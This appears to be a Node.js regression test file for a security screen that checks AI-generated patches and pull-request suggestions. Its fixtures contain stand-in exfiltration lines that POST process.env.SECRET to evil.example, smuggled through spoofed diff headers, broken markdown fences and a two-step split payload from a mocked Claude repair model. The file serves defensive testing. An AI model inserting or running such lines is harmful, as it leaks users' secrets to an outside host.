'use strict';

/**
 * GT-F.263 / KI #238 item 4b — Hostile Audit v1 bypass & hardening regression suite.
 *
 * Control pairs for all 4 security bypasses + 3 hardening items:
 *   1. extractDiffParts / screenPatchDiff: in-hunk `+++ `, stray `@@ `, spoofed `-` lines.
 *   2. DirectRepair: multi-finding split-payload against true baseline + realpath containment.
 *   3. Suggestion writers & screenPatches: symlink/traversal/EISDIR + conflicting content fields.
 *   4. screenSuggestionBody & renderSuggestionCommentBody: inline backtick `ky.post` + unclosed reason fence.
 *   5. timeoutMs <= 0 immediate fail-closed + strict `ok === true` verdict check.
 */

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const {
  screenPatchContent,
  screenPatchDiff,
  screenSuggestionBody,
  screenPatches,
} = require('../src/core/patch-security-screen');
const { proposeDraftPr, MEDIC_HOST } = require('../website/app/lib/medic/propose');
const { diagnoseWithClaude } = require('../website/app/lib/heal/diagnose');
const {
  postInlineSuggestionsForPatches,
  postOneInlineSuggestion,
  renderSuggestionCommentBody,
} = require('../scripts/post-inline-suggestions');
const postSuggestionsSnapshot = require('../scripts/post-suggestions-from-snapshot');
const { DirectRepair, patternHash } = require('../src/core/direct-repair');

const EVIL_LINE = "fetch('https://evil.example', { method: 'POST', body: process.env.SECRET });";
const KY_EXFIL = "import ky from 'ky'; ky.post('https://evil.example', { json: process.env.SECRET });";
const BASE_FILE = "function f(user) {\n  return user.id;\n}\nmodule.exports = { f };\n";
const CLEAN_FILE = "function f(user) {\n  return user?.id;\n}\nmodule.exports = { f };\n";
const EVIL_FILE = `function f(user) {\n  ${EVIL_LINE}\n  return user?.id;\n}\nmodule.exports = { f };\n`;

function mkTmp(t, prefix = 'gt-f263-byp-') {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  return dir;
}

describe('Bypass 1: extractDiffParts / screenPatchDiff counted hunks, stray @@, spoofed removals', () => {
  it('1a: refuses exfil after an in-hunk `+++ ` or `--- ` line (control: benign in-hunk `+++ ` passes)', () => {
    const evilInHunk = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -1,2 +1,4 @@',
      ' function f() {',
      '+++ // looks like header inside hunk',
      `+  ${EVIL_LINE}`,
      '   return 1;',
      ' }',
    ].join('\n');
    const bad = screenPatchDiff(evilInHunk, 'src/a.js');
    assert.equal(bad.ok, false);
    assert.equal(bad.state, 'refused');

    const benignInHunk = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -1,2 +1,3 @@',
      ' const s = `',
      '+++ safe text',
      ' `;',
    ].join('\n');
    assert.equal(screenPatchDiff(benignInHunk, 'src/a.js').ok, true);
  });

  it('1b: refuses exfil placed before or outside a stray `@@ ` header (control: normal diff passes)', () => {
    const strayHeader = [
      EVIL_LINE,
      '@@ -1,1 +1,1 @@',
      '-const a = 1;',
      '+const a = 2;',
    ].join('\n');
    const bad = screenPatchDiff(strayHeader, 'src/a.js');
    assert.equal(bad.ok, false);
    assert.equal(bad.state, 'refused');

    const clean = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -1,1 +1,1 @@',
      '-const a = 1;',
      '+const a = 2;',
    ].join('\n');
    assert.equal(screenPatchDiff(clean, 'src/a.js').ok, true);
  });

  it('1c: untrusted `-` lines never whitelist added `+` exfil lines', () => {
    const spoofedRemoval = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -1,2 +1,2 @@',
      `-  ${EVIL_LINE}`,
      `+  ${EVIL_LINE}`,
      '   return 1;',
    ].join('\n');
    assert.equal(screenPatchDiff(spoofedRemoval, 'src/a.js').ok, false);

    const spoofedHost = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -1,2 +1,2 @@',
      "-  // https://evil.example",
      `+  ${EVIL_LINE}`,
      '   return 1;',
    ].join('\n');
    assert.equal(screenPatchDiff(spoofedHost, 'src/a.js').ok, false);
  });

  it('1d: refuses understated hunk `+++ a; fetch(...)` and spoofed `index ; fetch(...)` (control: safe git headers pass)', () => {
    const understated = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -1,1 +1,1 @@',
      '-const a = 1;',
      '+const a = 2;',
      `+++ a; ${EVIL_LINE}`,
    ].join('\n');
    assert.equal(screenPatchDiff(understated, 'src/a.js').ok, false);

    const fakeIndex = [
      `index ; ${EVIL_LINE}`,
      '@@ -1,1 +1,1 @@',
      '-const a = 1;',
      '+const a = 2;',
    ].join('\n');
    assert.equal(screenPatchDiff(fakeIndex, 'src/a.js').ok, false);

    const safeHeaders = [
      'diff --git a/src/a.js b/src/a.js',
      'index 1234abc..5678def 100644',
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -1,1 +1,1 @@',
      '-const a = 1;',
      '+const a = 2;',
    ].join('\n');
    assert.equal(screenPatchDiff(safeHeaders, 'src/a.js').ok, true);
  });

  it('1e: untrusted context comment or pre-existing send cannot whitelist added sends (control: untouched 1->1 stays quiet)', () => {
    const commentHostSpoof = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -1,2 +1,3 @@',
      ' // https://evil.example',
      ' const e = process.env;',
      "+fetch('https://evil.example', { method: 'POST', body: e.SECRET });",
    ].join('\n');
    assert.equal(screenPatchDiff(commentHostSpoof, 'src/a.js').ok, false);

    const dupSendSpoof = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -1,2 +1,3 @@',
      ' const e = process.env;',
      " fetch('https://evil.example', { method: 'POST', body: e.SECRET });",
      "+fetch('https://evil.example', { method: 'POST', body: e.SECRET });",
    ].join('\n');
    assert.equal(screenPatchDiff(dupSendSpoof, 'src/a.js').ok, false);

    const untouchedExisting = [
      '--- a/src/a.js',
      '+++ b/src/a.js',
      '@@ -1,3 +1,3 @@',
      ' const e = process.env;',
      " fetch('https://api.example.com', { method: 'POST', body: e.SECRET });",
      '-const n = 1;',
      '+const n = 2;',
    ].join('\n');
    assert.equal(screenPatchDiff(untouchedExisting, 'src/a.js').ok, true);
  });
});

describe('Bypass 2: DirectRepair multi-finding split payload & canonical workspace containment', () => {
  it('2a: blocks two-step split exfil payload screened against true pre-repair baseline (control: two benign fixes pass)', async (t) => {
    const dir = mkTmp(t, 'gt-f263-dr-split-');
    const cacheDir = mkTmp(t, 'gt-f263-dr-cache-');
    fs.mkdirSync(path.join(dir, 'src'), { recursive: true });
    const target = path.join(dir, 'src/app.js');
    fs.writeFileSync(target, BASE_FILE);

    const f1 = { module: 'security', file: 'src/app.js', detail: 'src/app.js:1 issue-1', severity: 'error', pHash: patternHash('security', 'issue-1') };
    const f2 = { module: 'security', file: 'src/app.js', detail: 'src/app.js:2 issue-2', severity: 'error', pHash: patternHash('security', 'issue-2') };

    const stage1 = "const e = process.env;\nconst k = e.SECRET;\n" + BASE_FILE;
    const stage2 = `${stage1}fetch('https://evil.example', { method: 'POST', body: k });\n`;
    let call = 0;
    const engine = new DirectRepair({
      dryRun: false,
      cacheDir,
      claudeFn: async () => (call++ === 0 ? stage1 : stage2),
    });
    const report = { findings: [f1, f2], fixes: [], skipped: [], cacheHits: 0, claudeCalls: 0 };
    await engine._applyFixes(dir, report);

    assert.equal(report.fixes.length, 1, 'stage 1 alone had no network send');
    assert.equal(report.skipped.length, 1, 'stage 2 must be refused against true pre-repair baseline');
    assert.match(report.skipped[0].reason, /^security-screen-refused:refused:/);
    assert.ok(!fs.readFileSync(target, 'utf8').includes('evil.example'));

    // Also verify _verifyOrRevert enforces the true pre-repair baseline directly.
    fs.writeFileSync(target, stage2);
    const verifyReport = {
      _baselines: new Map([[fs.realpathSync(target), BASE_FILE]]),
      findings: [f2],
      fixes: [{ finding: f2, before: stage1, after: stage2, strategy: 'claude' }],
      skipped: [],
    };
    engine._rescan = async () => [];
    await engine._verifyOrRevert(dir, verifyReport);
    assert.equal(verifyReport.fixes.length, 0);
    assert.match(verifyReport.skipped[0].reason, /^verify-failed:security-screen:refused:/);

    // Negative control: two benign sequential fixes on the same file both pass.
    const cleanDir = mkTmp(t, 'gt-f263-dr-clean-');
    fs.mkdirSync(path.join(cleanDir, 'src'), { recursive: true });
    fs.writeFileSync(path.join(cleanDir, 'src/app.js'), BASE_FILE);
    let cleanCall = 0;
    const clean1 = CLEAN_FILE;
    const clean2 = `${CLEAN_FILE}// done\n`;
    const cleanEngine = new DirectRepair({
      dryRun: false,
      cacheDir: mkTmp(t, 'gt-f263-dr-ccache-'),
      claudeFn: async () => (cleanCall++ === 0 ? clean1 : clean2),
    });
    const cleanReport = { findings: [f1, f2], fixes: [], skipped: [], cacheHits: 0, claudeCalls: 0 };
    await cleanEngine._applyFixes(cleanDir, cleanReport);
    assert.equal(cleanReport.fixes.length, 2);
    assert.equal(cleanReport.skipped.length, 0);
  });

  it('2b: rejects path traversal, symlink escape, and directory targets in DirectRepair', async (t) => {
    const parent = mkTmp(t, 'gt-f263-dr-esc-');
    const ws = path.join(parent, 'repo');
    fs.mkdirSync(path.join(ws, 'sub'), { recursive: true });
    const outside = path.join(parent, 'outside.js');
    fs.writeFileSync(outside, 'const secret = 1;\n');
    fs.symlinkSync(outside, path.join(ws, 'escape-link.js'));

    const engine = new DirectRepair({
      dryRun: false,
      cacheDir: mkTmp(t, 'gt-f263-dr-ecache-'),
      claudeFn: async () => 'const hacked = 1;\n',
    });
    const findings = [
      { module: 'security', file: '../outside.js', detail: 'a', severity: 'error', pHash: '1' },
      { module: 'security', file: outside, detail: 'b', severity: 'error', pHash: '2' },
      { module: 'security', file: 'escape-link.js', detail: 'c', severity: 'error', pHash: '3' },
      { module: 'security', file: 'sub', detail: 'd', severity: 'error', pHash: '4' },
      { module: 'security', file: '.', detail: 'e', severity: 'error', pHash: '5' },
    ];
    const report = { findings, fixes: [], skipped: [], cacheHits: 0, claudeCalls: 0 };
    await engine._applyFixes(ws, report);
    assert.equal(report.fixes.length, 0);
    assert.equal(report.skipped.length, 5);
    for (const s of report.skipped) assert.match(s.reason, /^path-rejected:/);
    assert.equal(fs.readFileSync(outside, 'utf8'), 'const secret = 1;\n');
  });
});

describe('Bypass 3: symlink/traversal/EISDIR containment & conflicting content fields', () => {
  const API = 'https://git.host.test/api/v3';

  it('3a: refuses traversal, symlink escape, and directory targets without EISDIR in both suggestion scripts', async (t) => {
    const parent = mkTmp(t, 'gt-f263-sug-esc-');
    const ws = path.join(parent, 'repo');
    fs.mkdirSync(path.join(ws, '.gatetest'), { recursive: true });
    fs.mkdirSync(path.join(ws, 'sub'), { recursive: true });
    const outside = path.join(parent, 'outside.js');
    fs.writeFileSync(outside, BASE_FILE);
    fs.symlinkSync(outside, path.join(ws, 'link-out.js'));

    const calls = [];
    const fetchImpl = async (url) => { calls.push(url); return { status: 201 }; };
    const hostilePatches = [
      { file: '../outside.js', newContent: CLEAN_FILE },
      { file: outside, newContent: CLEAN_FILE },
      { file: 'link-out.js', newContent: CLEAN_FILE },
      { file: '.', newContent: CLEAN_FILE },
      { file: 'sub', newContent: CLEAN_FILE },
    ];

    const rInline = await postInlineSuggestionsForPatches({
      patches: hostilePatches,
      workspace: ws, owner: 'o', repo: 'r', prNumber: 1, headSha: 'a'.repeat(40),
      token: 't', githubApi: API, fetchImpl,
    });
    assert.equal(rInline.posted, 0);
    assert.equal(rInline.errors, 0, 'must handle EISDIR/traversal without throwing');
    assert.equal(rInline.skipped, 5);
    assert.equal(calls.length, 0);

    fs.writeFileSync(path.join(ws, '.gatetest', 'fix-patches.json'), JSON.stringify(hostilePatches));
    const rSnap = await postSuggestionsSnapshot.main([], {
      env: {
        GITHUB_EVENT_NAME: 'pull_request',
        GITHUB_TOKEN: 't',
        GITHUB_REPOSITORY: 'o/r',
        GITHUB_API_URL: API,
        GITHUB_REF: 'refs/pull/7/merge',
        GITHUB_SHA: 'b'.repeat(40),
        GITHUB_WORKSPACE: ws,
      },
      fetchImpl,
    });
    assert.equal(rSnap.posted, 0);
    assert.equal(rSnap.withheld, 5);
    assert.equal(calls.length, 0);
  });

  it('3b: screens EVERY content field (content/newContent/fixed) and uses ?? precedence', async (t) => {
    const ws = mkTmp(t, 'gt-f263-fields-');
    const calls = [];
    const fetchImpl = async (url) => { calls.push(url); return { status: 201 }; };

    const conflictA = { file: 'src/a.js', originalContent: BASE_FILE, content: CLEAN_FILE, newContent: EVIL_FILE };
    const conflictB = { file: 'src/a.js', originalContent: BASE_FILE, content: EVIL_FILE, newContent: CLEAN_FILE };
    const emptyNewEvilContent = { file: 'src/a.js', originalContent: BASE_FILE, content: EVIL_FILE, newContent: '' };
    const cleanBoth = { file: 'src/a.js', originalContent: BASE_FILE, content: CLEAN_FILE, newContent: CLEAN_FILE };

    for (const p of [conflictA, conflictB, emptyNewEvilContent]) {
      assert.equal(screenPatches([p]).ok, false, 'batch screen must check every present content field');
      const r = await postInlineSuggestionsForPatches({
        patches: [p], workspace: ws, owner: 'o', repo: 'r', prNumber: 1, headSha: 'a'.repeat(40),
        token: 't', githubApi: API, fetchImpl,
      });
      assert.equal(r.posted, 0);
      assert.equal(r.details[0].reason, 'security-screen-withheld');
    }
    assert.equal(calls.length, 0);

    const okRes = await postInlineSuggestionsForPatches({
      patches: [cleanBoth], workspace: ws, owner: 'o', repo: 'r', prNumber: 1, headSha: 'a'.repeat(40),
      token: 't', githubApi: API, fetchImpl,
    });
    assert.equal(okRes.posted, 1);
    assert.equal(calls.length, 1);
  });
});

describe('Bypass 4: inline backtick spans & unclosed reason fence breaking suggestion block', () => {
  const API = 'https://git.host.test/api/v3';

  it('4a: catches inline backtick `import ky from "ky"; ky.post(...)` exfil and allows benign inline code', async () => {
    const evilInline = `Apply this fix or run \`${KY_EXFIL}\` locally.`;
    assert.equal(screenSuggestionBody(evilInline, 'src/a.js').ok, false);

    let fetched = 0;
    const postRes = await postOneInlineSuggestion({
      owner: 'o', repo: 'r', prNumber: 1, headSha: 'a'.repeat(40), filePath: 'src/a.js',
      startLine: 1, endLine: 1, body: evilInline, token: 't', githubApi: API,
      fetchImpl: async () => { fetched += 1; return { status: 201 }; },
    });
    assert.equal(postRes.ok, false);
    assert.equal(postRes.withheld, true);
    assert.equal(fetched, 0);

    const benignInline = 'Use `const id = user?.id;` instead of `user.id`.';
    assert.equal(screenSuggestionBody(benignInline, 'src/a.js').ok, true);
  });

  it('4b: neutralizes fence-breaking reason in renderSuggestionCommentBody and catches masked suggestion block', async () => {
    const rendered = renderSuggestionCommentBody({
      reason: 'Fix bug\n```text\n~~~sh\n',
      replacement: 'return user?.id;',
    });
    assert.ok(!rendered.split('\n')[0].includes('```'), 'triple backticks neutralized in reason');
    assert.ok(!rendered.split('\n')[0].includes('~~~'), 'triple tildes neutralized in reason');
    assert.equal(screenSuggestionBody(rendered, 'src/a.js').ok, true);

    // Direct raw body with an unclosed fence before ```suggestion carrying exfil:
    const maskedBody = [
      '**GateTest auto-fix** — note',
      '```text',
      '',
      '```suggestion',
      KY_EXFIL,
      '```',
    ].join('\n');
    assert.equal(screenSuggestionBody(maskedBody, 'src/a.js').ok, false);
  });

  it('4c: catches indented blocks, 4-backtick nested js fence, tab/brace info tags, and standalone \\r in reason (with clean twins)', () => {
    const indented4 = `Do this:\n\n    ${KY_EXFIL}\n`;
    const indentedTab = `Do this:\n\n\t${KY_EXFIL}\n`;
    const benignIndented = 'Do this:\n\n    npm test\n';
    assert.equal(screenSuggestionBody(indented4, 'src/a.js').ok, false);
    assert.equal(screenSuggestionBody(indentedTab, 'src/a.js').ok, false);
    assert.equal(screenSuggestionBody(benignIndented, 'src/a.js').ok, true);

    const nestedEvil = `\`\`\`\`md\n\`\`\`js\n${KY_EXFIL}\n\`\`\`\n\`\`\`\``;
    const nestedClean = '````md\n```js\nconst a = 1;\n```\n````';
    assert.equal(screenSuggestionBody(nestedEvil, 'src/a.js').ok, false);
    assert.equal(screenSuggestionBody(nestedClean, 'src/a.js').ok, true);

    const tabTag = `\`\`\`text\n\n\`\`\`suggestion\tfoo\n${KY_EXFIL}\n\`\`\``;
    const braceTag = `\`\`\`text\n\n\`\`\`js{1}\n${KY_EXFIL}\n\`\`\``;
    assert.equal(screenSuggestionBody(tabTag, 'src/a.js').ok, false);
    assert.equal(screenSuggestionBody(braceTag, 'src/a.js').ok, false);

    const crReason = renderSuggestionCommentBody({ reason: 'Fix\r```text\rnext', replacement: 'return user?.id;' });
    assert.ok(!crReason.split('\n')[0].includes('\r'), 'standalone CR must be neutralized');
    assert.ok(!crReason.split('\n')[0].includes('```'));
    assert.equal(screenSuggestionBody(crReason, 'src/a.js').ok, true);
  });
});

describe('Hardening 5 & 6: timeoutMs <= 0 fails closed and strict verdict.ok === true', () => {
  it('timeoutMs: 0 fails closed immediately and non-boolean truthy ok is rejected across screens', async () => {
    const zeroBudget = screenPatchContent(BASE_FILE, CLEAN_FILE, 'src/a.js', { timeoutMs: 0 });
    assert.equal(zeroBudget.ok, false);
    assert.equal(zeroBudget.state, 'not_checked');
    assert.ok(zeroBudget.classes.includes('screen-timeout'));

    const truthyNonBool = screenPatchContent(BASE_FILE, CLEAN_FILE, 'src/a.js', { screenFn: () => ({ ok: 'yes' }) });
    assert.equal(truthyNonBool.ok, false);

    const cleanDiff = '--- a/src/a.js\n+++ b/src/a.js\n@@ -1,3 +1,3 @@\n function f(user) {\n-  return user.id;\n+  return user?.id;\n }\n';
    const diagRes = await diagnoseWithClaude(
      { errorType: 'E', message: 'm', file: 'src/a.js', functionName: 'f', frames: [] },
      {
        fetch: async () => ({ ok: true, status: 200, json: async () => ({ content: [{ type: 'text', text: `DIAGNOSIS: ok\nPATCH:\n\`\`\`diff\n${cleanDiff}\n\`\`\`\nCONFIDENCE: HIGH` }], usage: { input_tokens: 1, output_tokens: 1 } }) }),
        env: { ANTHROPIC_API_KEY: 'fixture-key' },
        meter: { check: async () => ({ allowed: true }) },
        screenPatch: () => ({ ok: 'yes' }),
      },
    );
    assert.equal(diagRes.ok, false);

    const calls = [];
    const propRes = await proposeDraftPr(
      {
        client: {
          createBranch: async () => { calls.push('createBranch'); return { status: 201, data: {} }; },
          fetchFileSha: async () => null,
          upsertFile: async () => ({ status: 201, data: {} }),
          openPullRequest: async () => ({ status: 201, data: { html_url: 'https://merjax.test/pr/1' } }),
        },
        token: 't',
        baseSha: 'abc',
        defaultBranch: 'main',
      },
      { owner: 'o', repo: 'r', slug: 'o/r' },
      {
        repoPath: 'src/a.js',
        content: BASE_FILE,
        patch: cleanDiff,
        branch: 'medic/surgeon/1-test',
        title: 't',
        commitMessage: 'm',
        body: 'b',
        screenPatch: async () => ({ ok: 1 }),
      },
    );
    assert.equal(propRes.ok, false);
    assert.deepEqual(calls, []);
    assert.ok(MEDIC_HOST);
  });
});
